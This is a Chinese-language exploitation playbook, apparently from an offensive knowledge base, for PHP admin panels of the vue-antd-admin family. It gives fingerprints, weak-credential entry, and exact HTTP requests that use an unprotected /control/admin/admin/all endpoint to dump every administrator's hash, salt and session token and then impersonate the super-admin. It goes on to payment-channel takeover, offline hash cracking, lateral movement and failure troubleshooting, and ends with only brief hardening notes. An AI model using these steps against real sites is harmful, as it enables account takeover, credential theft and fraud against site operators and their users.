# vue-antd-admin 系 PHP 后台：/control/admin/admin/all 泄露全量管理员口令哈希与可复用会话 token

## 一句话

任意一个**普通后台会话**调 `POST /control/admin/admin/all` 就返回全部管理员的
`username` + 13 字符口令哈希 + `salt` + **32 位十六进制会话 token**；
把其中任一 token 放进 `token:` 头请求 `/control/admin/admin/currentUser`，
服务端直接认成那条记录对应的账号（含超级管理员 `type=system`）——横向接管全部后台账号。

## 指纹 / 适用面

- 后台前端 Vue + Ant Design（vue-antd-admin 系），后端 API 统一前缀 `/control/`
- 响应统一 JSON：`{"errCode":<int>,"errMsg":"...","data"|"dataSet":...}`
- 未登录访问受保护接口固定回 **36 字节** `{"errCode":-10,"errMsg":"未登陆"}`（「陆」可作指纹）
- nginx + PHP-FPM；未登录请求也会下发 `Set-Cookie: PHPSESSID=...`（与鉴权无关）
- 鉴权头两种都认：`token: <token>` 与 `Cookie: Authorization=<token>`（按前端抓包为准）
- 管理员登录：`POST /control/admin/admin/login`（JSON，无验证码、无锁定）

## 前置条件

1. 一个能登录的后台账号（**不需要管理员**）。弱口令面见知识库
   `pad-global-control-admin-login-weakpass-admin1-token`（本例 `admin1/123456` 即命中）。
2. 能正确访问业务 vhost：必须钉 Host / SNI；多 A 记录的站群逐个试。
3. 本机若有 TUN/代理，先做 TEST-NET 负控（`192.0.2.123:443` 应 Timeout / 0B），
   再以 raw socket 绑物理网卡或 `curl --noproxy '*' --resolve <host>:443:<IP>` 直连。

## 复现（三条请求，缺一不可）

### 0) 基线（排除假响应）

```
GET /control/index/index HTTP/1.1
Host: <VHOST>
Connection: close
```
预期 `200` + **36B** `{"errCode":-10,"errMsg":"未登陆"}`。

### 1) 取低权会话 token

```
POST /control/admin/admin/login HTTP/1.1
Host: <VHOST>
Content-Type: application/json;charset=UTF-8

{"username":"admin1","type":"account","autoLogin":true,"password":"<PASSWORD>"}
```

预期 `200`，**79B**：

```json
{"errCode":0,"errMsg":"ok","data":{"token":"<REDACTED>"}}
```

### 2) 读全量管理员（漏洞点：无权限分级校验）

```
POST /control/admin/admin/all HTTP/1.1
Host: <VHOST>
Content-Type: application/json;charset=UTF-8
token: <LOW_PRIV_TOKEN>

{}
```

预期 `200`，约 **2310B**（10 条记录的规模），`dataSet` 每条形如：

```json
{"id":1,"username":"<USER>","password":"<REDACTED>","salt":"<REDACTED>","token":"<REDACTED>"},
{"id":2,"username":"<USER>","password":"<REDACTED>","salt":"<REDACTED>","token":"<REDACTED>"}
```

字段规律：`password` 13 字符（自定义编码的口令哈希）、`salt` 6 位、
`token` 32 位十六进制。**token 是服务端真实鉴权凭据，不是展示用字段。**

> 注：本实例 GET 同路径在带 token 时同样返回；先 POST 后 GET 各试一次。

### 3) 用记录里的 token 冒充对应账号（判据）

```
POST /control/admin/admin/currentUser HTTP/1.1
Host: <VHOST>
Content-Type: application/json;charset=UTF-8
token: <TARGET_RECORD_TOKEN>

{}
```

预期 `200`，约 **968B**，身份变成该记录：

```json
{"errCode":0,"errMsg":"ok","data":{"id":2,"username":"admin","type":"system",
 "power":{"system":{"router":"system",
 "children":["systemConfig","systemPays","systemAdmin","systemAdminGroup"]}}}}
```

`id` / `username` / `type` 与列表记录一致 ⇒ 冒充成立。
仍回 36B「未登陆」⇒ token 已轮换（改密/登出会换），换列表里其他记录的 token 重试。

## 判据表

| 现象 | 结论 |
|---|---|
| `200` + `dataSet` 数组含多条含 password/salt/token | 泄露成立 |
| `currentUser` 返回的 id/username 与所用 token 的记录一致 | 冒充成立（跨账号鉴权） |
| `200` 但 `dataSet` 只有自己一条 | 被裁成「本人可见」，本条不成立，改走 `detail?id=` IDOR |
| `errCode:-10` 36B | token 头名/载体不对、token 失效，或该接口单独鉴权 |
| `404` / 默认站页面 | Host/SNI 钉错，或多 A 记录打到了非业务节点 |

## 利用面

- **后台完全接管**：`systemConfig`（系统配置读写）、`systemPays`（支付通道）、
  `systemAdmin` / `systemAdminGroup`（管理员与权限组，可新建账号或改密持久化）、
  提现审核 / 代付等业务动作。
- **离线爆破**：`(username, password, salt)` 三元组一次性到手，无频控、不再触网。
  先用已知明文（如低权账号自己的口令）反推哈希算法，再批量跑其余账号。
- **横移**：同一 token 通常对该部署所有 `/control/*` 有效，可直接打
  `/control/member/pay/all` 一类的敏感读接口（见知识库
  `pad-vue-antd-admin-control-member-pay-all-merchant-rsa-key-p`）。

## 失败常见原因

1. **token 头名写错**：前端两种都发（Header `token` / Cookie `Authorization`），
   按抓包为准，两种都试。
2. **裸 IP 直连 404**：必须钉真实 Host/SNI；同应用常见两个 A 记录，逐个试。
3. **本机 TUN/代理假响应**：务必先跑 TEST-NET 负控，再用 raw socket 绑网卡或 `--noproxy`。
4. **把 36B「未登陆」当接口挂了**：那是正常鉴权返回；登录端点是白名单，回
   `errCode:0`/「用户名密码错误」才说明到了业务逻辑。
5. **拿 token 不复验**：必须用 `currentUser` 看返回的 id/username 是否变成目标账号，
   否则可能只是拿到一条无效/过期 token。

## 加固要点（防御视角）

- 列表接口按角色裁剪：非超管不得返回 password/salt，任何情况下不得返回会话 token。
- token 与账号绑定且服务端可吊销；列表中的 token 字段直接删掉。
- 口令哈希改为 bcrypt/argon2 加盐；13 字符自定义编码 + 6 位 salt 可离线爆破。